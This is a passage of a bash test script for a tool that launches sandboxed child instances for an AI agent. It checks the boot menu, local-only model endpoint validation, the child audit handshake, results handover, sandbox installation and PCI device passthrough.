( MK_TUI_MKULTRA="${W}/tui-rec"; MK_BOOT_ENV="${W}/has-boot.env"; MK_CONF="${W}/other.conf"; tui_boot_refresh ) > "${W}/tbr3.out"
eq "tui: with --conf another file, the shared boot menu is left alone" "$(wc -l < "${W}/tui.calls")" "0"
grep -q 'NOT changed' "${W}/tbr3.out" && ok "...and it says so" || bad "tui --conf boot refresh message" "$(cat "${W}/tbr3.out")"
for f in detection/resident-watch.sh scripts/security-audit.sh; do
    awk '/_mk_bad=/{c=NR} /^\. /{if(!s)s=NR} END{exit !(c && s && c < s)}' "${ROOT}/${f}" && ok "${f}: tree checked before anything is sourced" || bad "${f}: check order"
done
grep -q '^RestartPreventExitStatus=78' "${ROOT}/systemd/mkultra-watch.service" && ok "watcher unit does not restart after a refused tree" || bad "watcher unit"
# TUI: a saved or deleted preset updates the boot menu once it is installed
( MK_TUI_MKULTRA="${W}/tui-rec"; MK_BOOT_ENV="${W}/no-boot.env"; tui_boot_refresh ) > "${W}/tbr1.out"
grep -q 'not installed yet' "${W}/tbr1.out" && ok "tui: no boot menu yet - says how to add one" || bad "tui boot refresh (none)" "$(cat "${W}/tbr1.out")"
: > "${W}/tui.calls"; : > "${W}/has-boot.env"
( MK_TUI_MKULTRA="${W}/tui-rec"; MK_BOOT_ENV="${W}/has-boot.env"; tui_boot_refresh ) > "${W}/tbr2.out"
eq "tui: a preset change refreshes the installed boot menu" "$(cat "${W}/tui.calls")" "boot-entries refresh"

echo "== choose at boot (the menu before the desktop) =="
eq "pick default: saved" "$(BOOT_PICK_DEFAULT=saved tui_pick_default)" ""
eq "pick default: host" "$(BOOT_PICK_DEFAULT=host tui_pick_default)" "host"
eq "pick default: preset" "$(BOOT_PICK_DEFAULT=preset:big tui_pick_default)" "mkultra.preset=big"
eq "pick default: bad preset name = saved" "$(BOOT_PICK_DEFAULT='preset:../x' tui_pick_default)" ""
pick() { # answers... -> the words the menu wrote
    printf '%s\n' "$@" > "${W}/pick.ans"; rm -f "${W}/pick.out"
    ( MK_UI=plain UI_FD=9 BOOT_PICK_TIMEOUT=5 "${ROOT}/bin/mkultra" boot-pick --out "${W}/pick.out" 9<"${W}/pick.ans" ) >"${W}/pick.log" 2>&1
    [ -f "${W}/pick.out" ] && cat "${W}/pick.out" || echo MISSING
}
eq "boot menu: no key in time -> the default"  "$(pick "")" ""
eq "boot menu: host only"                      "$(pick choose host)" "host"
eq "boot menu: saved settings"                 "$(pick choose saved)" ""
eq "boot menu: other CPUs and memory"          "$(pick choose custom "2 3" 4G)" "mkultra.cpus=2-3 mkultra.memory=4G"
eq "boot menu: an answer stream that ends keeps the default" "$(pick choose)" ""
eq "boot menu: a bad memory size is asked again" "$(pick choose custom "2 3" 'x;y' "" 4G)" "mkultra.cpus=2-3 mkultra.memory=4G"
grep -q '__CHOICE__\|recorder' "${W}/pick.log" && bad "boot menu runs nothing itself" || ok "boot menu runs nothing itself"
grep -q 'mkultra-pick' "${ROOT}/lib/bootloader.sh" && grep -q 'mkultra.autolaunch=pick' "${ROOT}/lib/bootloader.sh" && ok "boot entry 'choose at boot' is written" || bad "pick entry"
grep -q '^Before=getty@tty1.service' "${ROOT}/systemd/mkultra-launch.service" && ok "launch unit runs before the tty1 login prompt" || bad "getty ordering"

echo "== files, model and sandbox =="
if command -v python3 >/dev/null; then
    for f in lib/console-filter.py lib/child-link.py lib/model-relay.py child/mkvsock.py child/broker.py child/sandbox.py child/inside.py child/probe.py; do
        python3 -c 'import ast,sys; ast.parse(open(sys.argv[1]).read())' "${ROOT}/${f}" 2>/dev/null && ok "python ${f}" || bad "python ${f}"
    done
    python3 "${T}/test_link.py" > "${W}/link.out" 2>&1 && ok "$(grep '^Ran' "${W}/link.out") (tests/test_link.py)" || bad "tests/test_link.py" "$(grep -E '^(FAIL|ERROR|AssertionError)' "${W}/link.out" | head -20)"
    # the command checks what it stores, and stores nothing it refuses
    E="${W}/ep"; mkdir -p "${E}"; cp "${ROOT}/etc/mkultra.conf.example" "${E}/c.conf"; chmod 644 "${E}/c.conf"
    ep() { MKULTRA_CONF="${E}/c.conf" MK_RUN="${E}/run" "${ROOT}/bin/mkultra" endpoint "$@"; }
    if [ "$(id -u)" = 0 ]; then
        for u in https://api.example.com http://192.168.1.2:11434 http://0.0.0.0:80; do
            ep set "${u}" --model m >/dev/null 2>&1 && bad "endpoint ${u} is refused" || ok "endpoint ${u} is refused"
        done
        ep set http://127.0.0.1:1 >/dev/null 2>&1 && bad "endpoint without a model name is refused" || ok "endpoint without a model name is refused"
        eq "a refused endpoint is not stored" "$(grep '^MODEL_ENDPOINT=' "${E}/c.conf" | cut -d'"' -f2)" ""
        ep set http://localhost:1 --model a:7b --model b >/dev/null 2>&1
        eq "endpoint on this host" "$(ep show | head -1)" "http://127.0.0.1:1 on this host, models: a:7b b"
        ep set child >/dev/null 2>&1; eq "endpoint in the child" "$(ep show | cut -d: -f1)" "child"
        ep off >/dev/null 2>&1; eq "endpoint off" "$(ep show | cut -d: -f1)" "none"
    fi
fi
eq "child words: nothing by default" "$(CHILD_LOCKDOWN=integrity MODEL_ENDPOINT="" mk_child_words)" ""
eq "child words: model on the host"  "$(CHILD_LOCKDOWN=integrity MODEL_ENDPOINT=http://127.0.0.1:1 mk_child_words)" "mkultra.model=relay"
eq "child words: model in the child" "$(CHILD_LOCKDOWN=integrity MODEL_ENDPOINT=child mk_child_words)" ""
mkdir -p "${W}/ssbin"; printf '#!/bin/sh\necho "LISTEN 0 1 *:5000 *:*"\n' > "${W}/ssbin/ss"; chmod 755 "${W}/ssbin/ss"
( PATH="${W}/ssbin:${PATH}"; mk_vsock_listeners_ok ) >/dev/null 2>&1 && bad "launch refused next to a vsock listener" || ok "launch refused next to a vsock listener"
printf '#!/bin/sh\n' > "${W}/ssbin/ss"
( PATH="${W}/ssbin:${PATH}"; mk_vsock_listeners_ok ) >/dev/null 2>&1 && ok "launch goes on without a vsock listener" || bad "vsock listener check"
printf '#!/bin/sh\necho broken >&2; exit 1\n' > "${W}/ssbin/ss"
( PATH="${W}/ssbin:${PATH}"; mk_vsock_listeners_ok ) >/dev/null 2>&1 && bad "launch refused when ss fails" || ok "launch refused when ss fails"
lk() { ( modprobe() { echo "loaded $1" >> "${W}/lk"; }; mk_py() { [ -z "$1" ] || { echo "  OSError: [Errno 19] No such device"; return "${LK}"; }; }; LK="$1"; : > "${W}/lk"; mk_vsock_link_ok 2>&1; echo "$?:$(cat "${W}/lk")" ) | tr '\n' ' '; }
eq "link: its module is loaded first" "$(lk 0)" "0:loaded mk_transport "
grep -q 'connection to a child (OSError: \[Errno 19\] No such device).*1:loaded' <<< "$(lk 1)" && ok "link: missing in this kernel, said before the launch" || bad "link missing" "$(lk 1)"
why() { ( MK_LOG_DIR="${W}/why"; mkdir -p "${MK_LOG_DIR}"; printf '%b' "$3" > "${MK_LOG_DIR}/console-agent.log"; mk_child_silent_why agent "$1" "$2" ); }
w_h='===== 2026-01-01 console of agent =====\n'; w_p='MKULTRA-AUDIT-PASS 40 checks\n'
eq "silent child: its audit runs on"   "$(why 0 PENDING x)" "it answers, but its audit is not finished"
eq "silent child: a slow answer"       "$(why 124 '' x)" "the host cannot reach it: its answer did not end in time"
eq "silent child: not reached"         "$(why 1 $'a\n  OSError: x' y)" "the host cannot reach it: OSError: x"
eq "silent child: it says it is fine"  "$(why 1 'OSError: x' "${w_h}${w_p}more\n")" "its console says that the sandbox holds, but the host cannot reach it: OSError: x"
eq "silent child: an earlier run was fine" "$(why 1 'OSError: x' "${w_h}${w_p}${w_h}boot\n")" "the host cannot reach it: OSError: x"
wy() { ( mk_instance_status() { echo active; }; mk_instance_exists() { :; }; mk_instance_id() { echo 1; }; MK_LOG_DIR="${W}/none"; mk_py() { echo "  OSError: y" >&2; return 1; }; CHILD_SANDBOX=on CHILD_AUDIT_WAIT=1; mk_child_wait_audit agent >/dev/null 2>&1; echo "$?:${MK_AUDIT_WHY}" ); }
eq "silent child: the wait keeps the last error" "$(wy)" "2:the host cannot reach it: OSError: y"
wa() { ( mk_instance_status() { echo active; }; mk_instance_exists() { :; }; mk_child_status() { printf '%s\n' "${ANSWER}"; }; CHILD_SANDBOX="$1"; CHILD_AUDIT_WAIT=1; ANSWER="$2"; mk_child_wait_audit agent ) > "${W}/wa.out" 2>&1; echo $?; }
eq "audit PASS is proof" "$(wa on 'PASS 3 of 3')" 0
eq "audit FAIL is refused" "$(wa on 'FAIL 2 of 3')" 1
eq "no sandbox where one is expected is refused" "$(wa on 'OFF x')" 1
eq "no sandbox where none is wanted" "$(wa off 'OFF x')" 0
eq "no answer is no proof" "$(wa on '')" 2
wa on $'PASS 3 of 3\n  note  the work folder is in memory: x' >/dev/null; grep -q 'gone at a stop' "${W}/wa.out" && ok "missing data partition is reported" || bad "missing data partition"
( MK_RUN="${W}/dry"; mkdir -p "${MK_RUN}"; : > "${MK_RUN}/relay.env"; MK_DRY_RUN=1 mk_relay_stop >/dev/null; [ -f "${MK_RUN}/relay.env" ] ) && ok "a dry run leaves the relay alone" || bad "relay in a dry run"
rs() { ( MK_RUN="${W}/rs"; MK_CONF="${W}/rs.conf"; printf 'MODEL_ENDPOINT="%s"\nMODEL_NAMES="m"\n' "$1" > "${MK_CONF}"; chmod 644 "${MK_CONF}"; systemctl() { :; }; mk_instance_id() { echo 3; }; MODEL_ENDPOINT=http://127.0.0.1:1 MODEL_NAMES=m; mk_relay_start agent >/dev/null 2>&1; [ -f "${MK_RUN}/relay.env" ] && echo started || echo none ); }
if [ "$(id -u)" = 0 ]; then
    eq "relay starts with the stored endpoint" "$(rs http://127.0.0.1:1)" started; rm -rf "${W}/rs"
    eq "an endpoint withdrawn during a launch is not offered" "$(rs '')" none
fi
# one run of a child is not the next one
rt() { ( MK_RUN="${W}/rt"; rm -rf "${MK_RUN}"; mkdir -p "${MK_RUN}"; CHILD_SANDBOX=on
    mk_instance_exists() { [ -z "${gone:-}" ]; }; mk_instance_status() { echo loaded; }; mk_kerf() { echo "kerf $1" >> "${MK_RUN}/calls"; [ "$1" != delete ] || gone=1; }; systemctl() { :; }; dmesg() { :; }
    mk_run_note run agent A; "$@" ) 2>/dev/null; }
rt_replaced() { MK_STOP_ONLY="agent|A"; mk_run_note run agent B; mk_instance_stop agent >/dev/null; echo "$?:$(cat "${MK_RUN}/calls" 2>/dev/null)"; }
rt_same() { MK_STOP_ONLY="agent|A" mk_instance_stop agent >/dev/null; echo "$?:$(tr '\n' ' ' < "${MK_RUN}/calls")"; }
rt_notes() { mk_run_note volatile agent A; mk_run_has volatile agent && echo yes; mk_run_note run agent B; mk_run_has volatile agent || echo no; }
# the child shuts down: its results are saved once, by whom and where to
rt_guard() { mk_load_config() { RESULTS_SAVE=true RESULTS_DIR="" RESULTS_USER=nobody FETCH_MAX_MB=5; }; MK_GUARD_POLL=0.1; ( sleep 20; : > "${MK_RUN}/over" ) >/dev/null 2>&1 & MK_HANDOVER="${MK_RUN}/none"; CHILD_ROOT_MODE=ram; RESULTS_SAVE=true RESULTS_DIR="" RESULTS_USER=nobody SUDO_USER="" FETCH_MAX_MB=5; MK_STATE="${MK_RUN}"; n=0
    mk_instance_id() { echo 1; }; getent() { echo "nobody:x:1:1::${MK_RUN}/home:/"; }; mk_instance_status() { [ -f "${MK_RUN}/over" ] && echo loaded || echo active; }
    mk_py() { shift; echo "$1 ${3:-} ${SUDO_UID:-}" >> "${MK_RUN}/py"; case "$1" in watch) [ "$(grep -c watch "${MK_RUN}/py")" -gt 1 ] ;; save) : > "${MK_RUN}/over"; echo "/x/1"; echo "1 file(s)"; return "${code:-0}" ;; esac; }
    code="$1"; mk_guard_run agent A >/dev/null; echo "$?:$(grep save "${MK_RUN}/py" | sed "s#${MK_RUN}##"):$(cat "${MK_RUN}/last-results" 2>/dev/null)"; }
rt_proven() { mk_child_wait_audit() { echo asked >> "${MK_RUN}/asked"; return "${answer}"; }; answer=0; mk_child_proven agent; echo "$?"; answer=1; mk_child_proven agent; echo "$?:$(grep -c . "${MK_RUN}/asked")"; }
rt_swapped() { mk_instance_status() { echo active; }; mk_child_status() { mk_run_note run agent B; echo "PASS 1 of 1"; }; CHILD_AUDIT_WAIT=2; mk_child_wait_audit agent A >/dev/null; echo "$?"; }
rt_stopped() { mk_instance_status() { echo absent; }; gone="$1"; CHILD_AUDIT_WAIT=2; mk_child_wait_audit agent A >/dev/null; echo "$?"; }
rt_relay() { : > "${MK_RUN}/relay.env"; systemctl() { [ "$1" = is-active ]; }; mk_relay_stop; echo "$?:$(ls "${MK_RUN}" | grep -c relay.env)"; }
eq "a stop decided for one run spares its successor" "$(rt rt_replaced)" "1:"
eq "a stop of the same run" "$(rt rt_same)" "0:kerf unload kerf delete "
eq "a note counts for its own run only" "$(rt rt_notes | tr '\n' ' ')" "yes no "
eq "a child that shuts down has its results saved, once" "$(rt rt_guard 0)" "0:save /home/mkultra-results $(id -u nobody):/x/1"
eq "no results, no folder" "$(rt rt_guard 5)" "0:save /home/mkultra-results $(id -u nobody):"
eq "a running child is asked for its audit every time" "$(rt rt_proven | tr '\n' ' ')" "0 1:2 "
eq "the proof of a successor is not the proof of this launch" "$(rt rt_swapped)" "3"
# who gets the results: 'to CID DIR MB [last]' as which user
rt_owner() { MK_STATE="${MK_RUN}/state"; mkdir -p "${MK_STATE}"; FETCH_MAX_MB=5; RESULTS_USER="$1" SUDO_USER="$2" RESULTS_DIR="$3"; mk_instance_id() { echo 1; }
    id() { case "$2" in ann) echo 1001 ;; bob) echo 1002 ;; root) echo 0 ;; *) return 1 ;; esac; }; getent() { echo "$2:x:1:1::/home/$2:/"; }
    mk_py() { echo "$2 $4 ${SUDO_UID:-none}${6:+ $6}" >> "${MK_RUN}/py"; return 5; }; mk_results_save agent A last >/dev/null; echo "$?:$(sed "s#${MK_RUN}##" "${MK_RUN}/py")"; }
eq "results: RESULTS_USER comes before who calls sudo" "$(rt rt_owner ann bob '')" "0:save /home/ann/mkultra-results 1001 last"
eq "results: else who calls sudo"              "$(rt rt_owner '' bob '')" "0:save /home/bob/mkultra-results 1002 last"
eq "results: root alone, not as root"          "$(rt rt_owner '' root /home/x)" "0:save /state/results none last"
eq "results: an account that is gone is not replaced by another" "$(rt rt_owner carl bob /home/x)" "0:save /state/results none last"
rt_again() { mk_load_config() { RESULTS_SAVE="${2:-true}"; }; MK_GUARD_POLL=0.1; MK_HANDOVER="${MK_RUN}/none"; CHILD_ROOT_MODE=ram; RESULTS_SAVE=true; mk_instance_id() { echo 1; }; mk_results_in_memory() { :; }; mk_py() { :; }
    mk_instance_status() { [ -f "${MK_RUN}/over" ] && echo loaded || echo active; }; mk_results_save() { echo x >> "${MK_RUN}/n"; [ "$(wc -l < "${MK_RUN}/n")" -lt "${1:+$ok}" ] && return "${code}"; : > "${MK_RUN}/over"; return 0; }
    code="$1" ok=2; [ "$1" = 1 ] || { ok=9; ( sleep 1; : > "${MK_RUN}/over" ) & }; mk_guard_run agent A >/dev/null; wc -l < "${MK_RUN}/n"; }
rt_slow() { MK_STATE="${MK_RUN}"; FETCH_MAX_MB=5 RESULTS_USER="" SUDO_USER="" RESULTS_DIR="" MK_SAVE_LONGEST=1; mk_instance_id() { echo 1; }; mkdir -p "${MK_RUN}/lib"; echo 'import time; time.sleep(8)' > "${MK_RUN}/lib/child-link.py"; MK_ROOT="${MK_RUN}"
    local t="${SECONDS}"; mk_results_save agent A last 2>&1 | grep -c 'took too long'; [ $(( SECONDS - t )) -lt 5 ] && echo quick; }
eq "a copy before a stop has an end" "$(rt rt_slow | tr '\n' ' ')" "1 quick "
eq "a save that fails at the end is tried again" "$(rt rt_again 1)" 2
rt_late() { MK_GUARD_POLL=0.1; MK_HANDOVER="${MK_RUN}/none"; CHILD_ROOT_MODE=ram; RESULTS_SAVE=true RESULTS_USER=ann; mk_instance_id() { echo 1; }; mk_results_in_memory() { :; }; mk_py() { :; }
    mk_instance_status() { [ -f "${MK_RUN}/over" ] && echo loaded || echo active; }; mk_results_save() { echo "$1 $2 ${RESULTS_USER}" >> "${MK_RUN}/n"; }
    mk_load_config() { : > "${MK_RUN}/over"; RESULTS_USER=bob RESULTS_SAVE="${now}"; }; now="$1"; mk_guard_run agent A >/dev/null; cat "${MK_RUN}/n"; }
eq "the settings at the end count: who gets them" "$(rt rt_late true)" "agent A bob"
eq "the settings at the end count: turned off"    "$(rt rt_late false)" ""
# a setting taken out of the file meanwhile, and a broker that is away for a while
rt_gone() { mk_load_config() { : "${RESULTS_SAVE:=true}" "${RESULTS_USER:=}"; }; RESULTS_USER=ann; RESULTS_SAVE=true; MK_GUARD_POLL=0.05 MK_GUARD_RETRY=1 MK_HANDOVER="${MK_RUN}/none"; mk_instance_id() { echo 1; }; mk_results_in_memory() { :; }
    mk_py() { echo x >> "${MK_RUN}/py"; [ "$(wc -l < "${MK_RUN}/py")" -gt 12 ]; }; mk_instance_status() { [ -f "${MK_RUN}/over" ] || [ "${SECONDS}" -gt "${until}" ] && echo loaded || echo active; }; until=$(( SECONDS + 15 ))
    mk_results_save() { echo "to:${RESULTS_USER}" > "${MK_RUN}/n"; : > "${MK_RUN}/over"; }; mk_guard_run agent A >/dev/null; cat "${MK_RUN}/n"; }
eq "a broker that was away is watched again, a recipient taken out gets nothing" "$(rt rt_gone)" "to:"
rt_conf() { MK_CONF="${MK_RUN}/other.conf"; MK_HANDOVER="${MK_RUN}/h"; : > "${MK_HANDOVER}"; systemctl() { :; }; systemd-run() { echo "$*" > "${MK_RUN}/unit"; }; mk_have() { :; }; mk_guard_start agent A; sed "s#$(readlink -f "${MK_RUN}")#RUN#; s/.*bin.mkultra //" "${MK_RUN}/unit"; }
eq "the guard uses the settings file of the launch" "$(rt rt_conf)" "--conf RUN/other.conf _guard agent A"
eq "one that is refused is not"                  "$(rt rt_again 3)" 1
rt_old() { mk_instance_status() { echo active; }; mk_child_status() { printf 'PASS 1 of 1\n  note  the work folder is in memory: x\n'; }; CHILD_ROOT_MODE=disk CHILD_BUILD_VERSION="$1" CHILD_AUDIT_WAIT=2; mk_child_wait_audit agent A 2>&1 | grep -c 'older version'; }
eq "an older child on a disk that works in memory: said"  "$(rt rt_old 2)" 1
eq "one that saves them itself: not"                      "$(rt rt_old 4)" 0
eq "a current one: not"                                   "$(rt rt_old "${MK_CHILD_BUILD_VERSION}")" 0
rt_undo() { mk_instance_stop() { return "${stuck}"; }; : > "${MK_RUN}/active-instance"; stuck=1; mk_run_undo agent A; echo "$?:$(ls "${MK_RUN}" | grep -c active-instance)"; stuck=0; mk_run_undo agent A; echo "$?:$(ls "${MK_RUN}" | grep -c active-instance)"; }
rt_left() { : > "${MK_RUN}/relay.env"; systemctl() { [ "$1" = is-active ]; }; MODEL_ENDPOINT="" MODEL_NAMES=""; mk_relay_left_over && echo left; rm "${MK_RUN}/relay.env"; mk_relay_left_over || echo none; }
rt_conf() { local i; MK_CONF="${MK_RUN}/c/x.conf"; mkdir "${MK_RUN}/c"; for i in 1 2 3 4 5 6 7 8 9 10 11 12; do mk_config_set_many "KEY_${i}" "${i}" & done; wait; grep -c '^KEY_' "${MK_CONF}"; }
eq "a child that could not be stopped stays on record" "$(rt rt_undo | tr '\n' ' ')" "1:1 0:0 "
eq "a relay that outlived the withdrawal is seen" "$(rt rt_left | tr '\n' ' ')" "left none "
eq "config changes at the same time are all kept" "$(rt rt_conf)" "12"
rt_withdraw() { : > "${MK_RUN}/relay.env"; mk_config_set_many() { ls "${MK_RUN}" | grep -c relay.env; :; }; ( mk_endpoint_withdraw MODEL_ENDPOINT "" ); }
rt_exists() { mk_instance_create agent 1 1G >/dev/null; echo "$?:$(cat "${MK_RUN}/calls" 2>/dev/null)"; }
rt_off() { mk_instance_status() { echo active; }; mk_child_status() { printf 'OFF no sandbox\n  note  the work folder is in memory: x\n'; }; CHILD_SANDBOX=off; mk_child_wait_audit agent >/dev/null; echo "$?:$(mk_run_has volatile agent && echo noted)"; }
rt_vol() { mk_instance_status() { echo active; }; mk_child_status() { printf '%s\n' "${ANSWER}"; }; local n="  note  the work folder is in memory: x"; CHILD_ROOT_MODE=disk
    for ANSWER in $'PASS 1 of 1\n'"${n}" 'PASS 1 of 1' 'PENDING not yet' ''; do mk_work_volatile agent; echo $?; done
    ANSWER='PASS 1 of 1'; mk_child_wait_audit agent >/dev/null; ANSWER=''; mk_work_volatile agent; echo $?; CHILD_ROOT_MODE=ram; mk_work_volatile agent; echo $?; }
eq "a stop knows when it cannot tell where the work is" "$(rt rt_vol | tr '\n' ' ')" "0 1 2 2 1 0 "
rt_int() { mk_instance_status() { echo active; }; mk_child_status() { :; }; mk_instance_stop() { echo "stopped ${MK_STOP_ONLY}" > "${MK_RUN}/st"; gone=1; }; CHILD_AUDIT_WAIT=20
    ( trap 'mk_launch_interrupted agent A' TERM; mk_child_wait_audit agent A >/dev/null ) & sleep 1; kill -TERM $!; wait $!; echo $?; cat "${MK_RUN}/st"; }
eq "an interrupted launch leaves no unproven child" "$(rt rt_int | tr '\n' ' ')" "130 stopped agent|A "
rt_edit() { MK_CONF="${MK_RUN}/c/x.conf"; mkdir "${MK_RUN}/c"; printf 'A="1"\nMODEL_ENDPOINT="http://127.0.0.1:1"\n' > "${MK_CONF}"; export MK_CONF
    printf '#!/bin/sh\nsed -i s/1/2/ "$1"\n[ -z "$RACE" ] || sed -i "/^MODEL/d" "$MK_CONF"\n' > "${MK_RUN}/ed"; chmod 755 "${MK_RUN}/ed"; export EDITOR="${MK_RUN}/ed"
    RACE="" mk_config_edit; echo "$?:$(head -1 "${MK_CONF}"):$(ls "${MK_RUN}/c" | wc -l)"; export RACE=1; mk_config_edit; echo "$?:$(grep -c MODEL "${MK_CONF}")"; }
eq "an edited config does not bring back a withdrawn model" "$(rt rt_edit | grep : | tr '\n' ' ')" '0:A="2":1 1:0 '
rt_lock() { local fd; exec {fd}> "${MK_RUN}/children.lock"; flock "${fd}"; MK_CHILDREN_LOCK_WAIT=1 mk_instance_stop agent >/dev/null; echo "$?:$(cat "${MK_RUN}/calls" 2>/dev/null)"; exec {fd}>&-; mk_children_lock; mk_children_locked true; flock -n "${MK_RUN}/children.lock" true || echo held; mk_children_unlock; flock -n "${MK_RUN}/children.lock" true && echo free; }
eq "a withdrawn model has no relay before its setting goes" "$(rt rt_withdraw)" "0"
eq "a launch does not take over an instance that is there" "$(rt rt_exists)" "1:"
eq "work in memory is noted for a child without a sandbox too" "$(rt rt_off)" "0:noted"
eq "starting and stopping children takes turns" "$(rt rt_lock | tr '\n' ' ')" "1: held free "
eq "a launch can tell a stop from a missing audit result" "$(rt rt_stopped 1)$(rt rt_stopped "")" "32"
eq "a relay that does not stop is reported and kept on file" "$(rt rt_relay)" "1:1"
eq "memory check counts the files brought along" "$(CHILD_RAMROOT_MIB=100 MK_LAUNCH_FILES_MIB=100 mk_ramroot_need_mib)" "1012"
# the child's side, installed into a fake child root
if [ "$(id -u)" = 0 ]; then
    CR="${W}/croot"; mkdir -p "${CR}"/{etc/ssl,usr/bin,usr/lib}; ln -s usr/bin "${CR}/bin"; ln -s usr/lib "${CR}/lib"; touch "${CR}/usr/bin/systemd-nspawn" "${CR}/usr/bin/python3"; chmod 755 "${CR}"/usr/bin/*
    printf 'root:x:0:0::/root:/bin/sh\nagent:x:1000:1000::/home/agent:/bin/bash\n' > "${CR}/etc/passwd"; printf 'root:x:0:\nagent:x:1000:\n' > "${CR}/etc/group"; printf 'root:!:1::::::\nagent:!:1::::::\n' > "${CR}/etc/shadow"
    ( usermod() { sed -i "s|^\(agent:.*:\)[^:]*\$|\1$4|" "$2/etc/passwd"; }; MK_ROOT="${ROOT}"; CHILD_AGENT_SUDO=false; mk_child_install_sandbox "${CR}" ram ) > "${W}/sb.out" 2>&1 \
        && ok "sandbox installs into a child root" || bad "sandbox install" "$(cat "${W}/sb.out")"
    eq "every program a child unit starts is installed" "$(for p in $(sed -n 's/^ExecStart=\([^ ]*\).*/\1/p' "${CR}"/etc/systemd/system/mkultra-*.service); do case "${p}" in /usr/local/*) [ -x "${CR}${p}" ] || echo "${p}" ;; esac; done)" ""
    eq "agent's login leads into the sandbox" "$(awk -F: '$1=="agent"{print $7}' "${CR}/etc/passwd")" "/usr/local/lib/mkultra/login"
    eq "sudo allows agent one exact command" "$(grep -v '^#' "${CR}/etc/sudoers.d/20-mkultra-sandbox")" "agent ALL=(root) NOPASSWD: /usr/local/lib/mkultra/sandbox.py enter"
    eq "no hashes in the root the agent sees" "$(find "${CR}/srv/agent" -name 'shadow*' -o -name 'sudoers*')" ""
    ( MK_ROOT="${ROOT}"; CHILD_AGENT_SUDO=true; mk_child_install_sandbox "${CR}" disk ) >/dev/null 2>&1; grep -q '"root": "disk", "sandbox": "off"' "${CR}/etc/mkultra-child.json" && ok "CHILD_AGENT_SUDO=true is recorded as no sandbox" || bad "sandbox off"
fi
echo "== giving screen, keyboard and the rest to the child"
H="${W}/hand"; mkdir -p "${H}/sys/bus/pci/drivers/hostdrv" "${H}/sys/class/drm" "${H}/sys/kernel/iommu_groups"
hdev() { # PCI CLASS GROUP [driverless]
    local p="${H}/sys/bus/pci/devices/$1" g="${H}/sys/kernel/iommu_groups/$3"
    mkdir -p "${p}" "${g}/devices"; echo "$2" > "${p}/class"; echo 0 > "${p}/boot_vga"
    ln -sfn "${g}" "${p}/iommu_group"; ln -sfn "${p}" "${g}/devices/$1"
    [ -n "${4:-}" ] || ln -sfn "${H}/sys/bus/pci/drivers/hostdrv" "${p}/driver"
}
hdev 0000:00:01.0 0x060400 1;  hdev 0000:01:00.0 0x030000 1; hdev 0000:01:00.1 0x040300 1   # bridge, GPU, its sound
hdev 0000:02:00.0 0x010802 2;  hdev 0000:03:00.0 0x0c0330 3; hdev 0000:04:00.0 0x020000 4   # host's NVMe, USB, network
hdev 0000:05:00.0 0x0c0330 5;  hdev 0000:05:00.1 0x020000 5                                  # USB grouped with a second NIC
hdev 0000:05:00.2 0x0c0330 5                                                                 # and with another USB
hdev 0000:06:00.0 0x040300 6;  hdev 0000:06:00.1 0x050000 6 driverless
husable() { ( MK_SYSROOT="${H}"; ALLOW_HOST_LOCKOUT=false; ALLOW_DEVICES_WITHOUT_IOMMU=false
    DET_GPUS="0000:01:00.0|x|x|boot-display"; DET_NICS="0000:04:00.0|x|x|default-network"; DET_USB_CONTROLLERS="0000:03:00.0|x|x|keyboard"; DET_STORAGE_CONTROLLERS=""
    mk_host_disks() { echo nvme0n1; }; mk_pci_of_dev() { [ "$1" = nvme0n1 ] && echo 0000:02:00.0; }; mk_pci_carries_disk() { return 1; }
    mk_devices_usable "$1" 2>"${W}/hand.err" ); }
eq "everything but the NIC: the host's only disk stays, the rest goes" "$(husable '0000:00:01.0 0000:01:00.0 0000:01:00.1 0000:02:00.0 0000:03:00.0 0000:06:00.0')" "0000:01:00.0 0000:01:00.1 0000:03:00.0 0000:06:00.0"
grep -q "0000:02:00.0.*host's own disk" "${W}/hand.err" && ok "says why the disk stays" || bad "disk message" "$(cat "${W}/hand.err")"
eq "a graphics card brings the rest of its group" "$(husable 0000:01:00.0 | tr ' ' '\n' | sort | tr '\n' ' ')" "0000:01:00.0 0000:01:00.1 "
eq "no network adapter comes along unasked" "$(husable '0000:01:00.0 0000:01:00.1 0000:05:00.0 0000:05:00.2')" "0000:01:00.0 0000:01:00.1"
eq "with screen and keyboard gone the host keeps its network" "$(husable '0000:01:00.0 0000:01:00.1 0000:03:00.0 0000:04:00.0')" "0000:01:00.0 0000:01:00.1 0000:03:00.0"
eq "a saved device that is gone is left out" "$(husable '0000:03:00.0 0000:77:00.0')" "0000:03:00.0"
( MK_LAUNCH_DEVICES=x; husable 0000:77:00.0 ) >/dev/null && bad "a device named for this launch must exist" || ok "a device named for this launch must exist"
hscreen() { ( MK_SYSROOT="${H}"; mk_screens_in "$1" ); }
echo 1 > "${H}/sys/bus/pci/devices/0000:01:00.0/boot_vga"
eq "screen: the firmware's card when no driver can tell" "$(hscreen '0000:01:00.0 0000:03:00.0')" "0000:01:00.0"
hc="${H}/sys/bus/pci/devices/0000:01:00.0/drm/card0/card0-DP-1"; mkdir -p "${hc}"; ln -s "${hc}" "${H}/sys/class/drm/card0-DP-1"; echo disconnected > "${hc}/status"
eq "screen: a card without a monitor is none" "$(hscreen 0000:01:00.0)" ""
echo connected > "${hc}/status"
eq "screen: a card with a monitor" "$(hscreen 0000:01:00.0)" "0000:01:00.0"
eq "screen: not when the card stays" "$(hscreen 0000:03:00.0)" ""
eq "child messages go to its screen too" "$(MK_SYSROOT="${H}"; mk_child_consoles '0000:03:00.0 0000:01:00.0')" "console=tty0 console=mktty0"
hfit() { ( CHILD_ROOT_MODE="$1" CHILD_BUILD_VERSION="$2" CHILD_BUILT_FOR="$3"; mk_child_image_misfit "$4" ) >/dev/null && echo rebuild || echo fits; }
eq "image: from an older version"   "$(hfit ram 0 '' 0000:03:00.0)" rebuild
eq "image: built for other devices" "$(hfit ram "${MK_CHILD_BUILD_VERSION}" 0000:03:00.0 '0000:01:00.0 0000:03:00.0')" rebuild
eq "image: built for these"         "$(hfit ram "${MK_CHILD_BUILD_VERSION}" '0000:01:00.0 0000:03:00.0' 0000:03:00.0)" fits
hold="$(mk_ramroot_path "${HOST_KERNEL_VERSION:-$(uname -r)}")"; mkdir -p "$(dirname "${hold}")"
eq "image: no devices, no image"      "$(hfit ram 3 '' '')" fits
: > "${hold}"
eq "image: older version rebuilds with or without a graphics card" "$(MK_SYSROOT="${H}"; hfit ram 4 '' '') $(MK_SYSROOT="${H}"; hfit ram 5 0000:01:00.0 0000:01:00.0)" "rebuild rebuild"
eq "image: no devices, an older version" "$(hfit ram 3 '' '')" rebuild
rm -f "${hold}"
